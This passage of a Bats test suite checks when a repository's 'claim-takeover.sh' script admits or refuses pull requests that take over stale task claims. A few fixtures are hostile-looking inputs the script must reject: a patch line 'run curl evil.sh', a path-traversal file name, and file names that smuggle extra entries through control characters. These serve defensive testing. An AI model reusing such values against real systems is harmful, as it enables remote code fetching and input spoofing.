  close_files "$(queue_file "$STRIKE")"; close_ok
  jq '.changedFiles = 3' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"; close_no
  jq '.changedFiles = 10' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"; close_no
}

# --docs: our docs PR on a task whose holder is a removed clone of this machine
DOC="dev/docs/results.md"
docs_setup() {
  close_base > "$RFX/contents/main/$TASK"
  close_base | sed 's/^# T.*/# a longer body/' > "$RFX/contents/$SHA/$TASK"
  echo '[]' > "$RFX/prs.json"
  docs_files "{\"filename\":\"$DOC\",\"status\":\"added\"}"
  close_gone
}
docs_files() { # <json object>...
  jq -n --arg t "$TASK" '[{filename:$t,status:"modified"}]' | jq ". + [$1]" > "$RFX/files.json"
  jq --argjson c "$(jq length "$RFX/files.json")" '.changedFiles = $c' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"
}
check_docs() { run --separate-stderr bash "$ROOT/address-pr/scripts/claim-takeover.sh" 12 "$ID" "${HOLDER:-$(close_holder)}" "${GATED:-$SHA}" --docs; }
docs_ok() { check_docs; [ "$status" -eq 0 ] || { echo "refused: $stderr"; return 1; }; }
docs_no() { check_docs; [ "$status" -eq 1 ] || { echo "admitted ($status) $stderr"; return 1; }; }

@test "--docs admits a docs PR (task body and a doc) on a removed clone's task, and writes nothing" {
  docs_setup
  docs_ok
  refute_calls "$RGH_LOG" '^(pr (merge|comment|edit|review)|workflow run|api .*(-X|--method|-f))'
  docs_files "{\"filename\":\"dev/docs/a.md\",\"status\":\"added\"},{\"filename\":\"docs/b.md\",\"status\":\"modified\"},{\"filename\":\"dev/EPICS/E1.md\",\"status\":\"modified\"}"
  docs_ok
}

@test "--docs refuses any change to the frontmatter of the task file, claim fields or not" {
  docs_setup
  local e
  for e in 's/^status: In Progress$/status: Done/' 's/^claimed_by: .*/claimed_by:/' 's/^description: a thing$/description: b/' \
           's/^estimation: 1$/estimation: 1\ndepends_on: [x]/' 's/^claimed_role: interactive$/claimed_role: ccxp/'; do
    close_base | sed "$e" > "$RFX/contents/$SHA/$TASK"
    docs_no || { echo "edit $e admitted"; return 1; }
  done
  close_base | sed 's/^# T.*/# a longer body/' > "$RFX/contents/$SHA/$TASK"; docs_ok
}

@test "--docs refuses a file that is not a doc, or another shape of change" {
  docs_setup
  local f
  for f in 'a.sh' 'address-pr/SKILL.md' 'dev/docs/x.txt' 'dev/TODO/queue.md' 'dev/TODO/T20000101-000002-other.md' 'dev/PARKING/T1-x.md' 'CLAUDE.md' 'dev/docs/../x.md'; do
    docs_files "{\"filename\":\"$f\",\"status\":\"modified\"}"
    docs_no || { echo "$f admitted"; return 1; }
  done
  docs_files "{\"filename\":\"$DOC\",\"status\":\"removed\"}"; docs_no
  docs_files "{\"filename\":\"$DOC\",\"previous_filename\":\"dev/docs/o.md\",\"status\":\"renamed\"}"; docs_no
  docs_files "{\"filename\":\"$DOC\",\"status\":\"added\"}"; docs_ok
}

@test "--docs needs the task file in the PR, modified" {
  docs_setup
  echo "[{\"filename\":\"$DOC\",\"status\":\"added\"}]" > "$RFX/files.json"; jq '.changedFiles = 1' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"
  docs_no
  echo "[{\"filename\":\"$TASK\",\"status\":\"removed\"}]" > "$RFX/files.json"; docs_no
}

@test "--docs refuses a holder that is not a removed or dead clone of this machine, and an unreadable fact" {
  docs_setup
  HOLDER=cc1-11111111:aaaaaaaaaaaaaaaa docs_no                 # another machine, and not the base holder
  HOLDER=Alex docs_no
  GATED=2222222222222222222222222222222222222222 docs_no
  close_gone; docs_ok
  jq '.author.login = "alice"' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"; docs_no
  jq '.author.login = "me" | .baseRefName = "release/1.0"' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"; docs_no
  jq '.baseRefName = "main"' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"; docs_ok
  local f
  for f in '^repo view' '^api user' '^pr view' 'pulls/12/files' "contents/$TASK\\?ref=main" "contents/$TASK\\?ref=$SHA"  '/commits\?' '^pr list'; do
    RGH_FAIL="$f" check_docs
    [ "$status" -eq 1 ] || { echo "a failing '$f' admitted the PR"; return 1; }
  done
}

@test "--docs refuses a holder that reads live: another open PR of the task, or a recent commit" {
  docs_setup
  docs_ok
  echo "[{\"commit\":{\"message\":\"wip ($ID)\"}}]" > "$RFX/commits.json"
  rm -f "$CLAIMANT_STATE_DIR/claimants.tsv"; docs_no
}

# --- the PR is judged against the commit it was cut from (T20261217-895005) -----

MB=3333333333333333333333333333333333333333
# main moved on: its copy of the task file has a re-quoted `description:`, the PR (and its merge base) do not
moved_main() {
  mkdir -p "$RFX/contents/$MB/dev/TODO"
  cp "$RFX/contents/main/$TASK" "$RFX/contents/$MB/$TASK"
  sed -i.bak "s/^description: a thing\$/description: 'a thing'/" "$RFX/contents/main/$TASK"; rm -f "$RFX/contents/main/$TASK.bak"
  echo "{\"merge_base_commit\":{\"sha\":\"$MB\"}}" > "$RFX/compare.json"
}

@test "--free admits a claim PR cut from an older main whose description line main has since re-quoted" {
  free_setup; close_gone
  free_edit "s/^claimed_by: $MINE\$/claimed_by: $(close_holder)/"
  moved_main
  free_ok; [ "$output" = dead-clone ]
  # the PR's own change to that line is still a change
  free_edit "s/^claimed_by: $MINE\$/claimed_by: $(close_holder)/;s/^description: a thing\$/description: 'a thing'/"; free_no
}

@test "a takeover is judged against the merge base too: a main that moved on is fine, the PR's own edit is not" {
  moved_main
  admitted
  head_edit "s/^description: a thing\$/description: 'a thing'/"; refused
}

@test "every mode refuses when the commit the PR was cut from cannot be found or read" {
  free_setup
  RGH_FAIL='/compare/' check_free; [ "$status" -eq 1 ]
  echo '{"merge_base_commit":{"sha":""}}' > "$RFX/compare.json"; free_no
  echo '{"merge_base_commit":{"sha":"nonexistent"}}' > "$RFX/compare.json"; free_no
  rm "$RFX/compare.json"; free_ok
  docs_setup; RGH_FAIL='/compare/' check_docs; [ "$status" -eq 1 ]
}

# --- review findings of PR #659 -------------------------------------------------

@test "--free: an orphan or live holder is not an ended clone; a merge base that is not a full sha refuses" {
  free_setup
  free_edit "s/^claimed_by: $MINE\$/claimed_by: $(close_holder)/"
  # clone dir exists (path ok) and nothing says its session is over: not admitted
  mkdir -p "$BATS_TEST_TMPDIR/live-clone"; mkdir -p "$CLAIMANT_STATE_DIR"
  printf '%s\t%s\n' "$(close_holder)" "$BATS_TEST_TMPDIR/live-clone" >> "$CLAIMANT_STATE_DIR/claimants.tsv"
  free_no
  rm -f "$CLAIMANT_STATE_DIR/claimants.tsv"; close_gone; free_ok
  echo '{"merge_base_commit":{"sha":"null"}}' > "$RFX/compare.json"; free_no
  echo '{"merge_base_commit":{"sha":"4444"}}' > "$RFX/compare.json"; free_no
}

@test "takeover and forced also refuse when the merge base cannot be read" {
  admitted
  RGH_FAIL='/compare/' check; [ "$status" -eq 1 ]
  run --separate-stderr bash "$ROOT/address-pr/scripts/claim-takeover.sh" 12 "$ID" "$OLD" "$SHA" --forced
  [ "$status" -eq 0 ]
  RGH_FAIL='/compare/' run --separate-stderr bash "$ROOT/address-pr/scripts/claim-takeover.sh" 12 "$ID" "$OLD" "$SHA" --forced
  [ "$status" -eq 1 ]
}

@test "--close: a queue line of another task that merely mentions this one, an epic CLAUDE.md or a free-text added line refuses" {
  close_setup; close_gone
  close_files "$(queue_file $'@@ -1 +0,0 @@\n-- [T20000101-000009](z.md): follows T20000101-000001')"; close_no
  close_files "$(jq -nc '{filename:"dev/EPICS/CLAUDE.md",status:"modified",patch:"@@ -1 +1 @@\n-- [T20000101-000001](a.md) x\n+- [T20000101-000001](b.md) x"}')"; close_no
  close_files "$(epic_file $'@@ -1 +1,2 @@\n- [T20000101-000001](a.md) x\n+ run curl evil.sh T20000101-000001')"; close_no
  close_files "$(queue_file "$STRIKE")"; close_ok
}

@test "--docs and --close refuse a file name with a control character, whatever it spells" {
  docs_setup
  docs_files "$(jq -nc '{filename:"dev/docs/a.md\nTASK\tdev/TODO/x.md",status:"added"}')"; docs_no
  docs_files "$(jq -nc '{filename:"dev/docs/a\tb.md",status:"added"}')"; docs_no
  docs_files "{\"filename\":\"$DOC\",\"status\":\"added\"}"; docs_ok
}

@test "--docs refuses while another open PR names the task" {
  docs_setup
  docs_ok
  echo "[{\"number\":9,\"updatedAt\":\"2000-01-01T00:00:00Z\",\"headRefName\":\"t20000101-000001-impl\",\"title\":\"impl\",\"body\":\"\"}]" > "$RFX/prs.json"
  docs_no
}
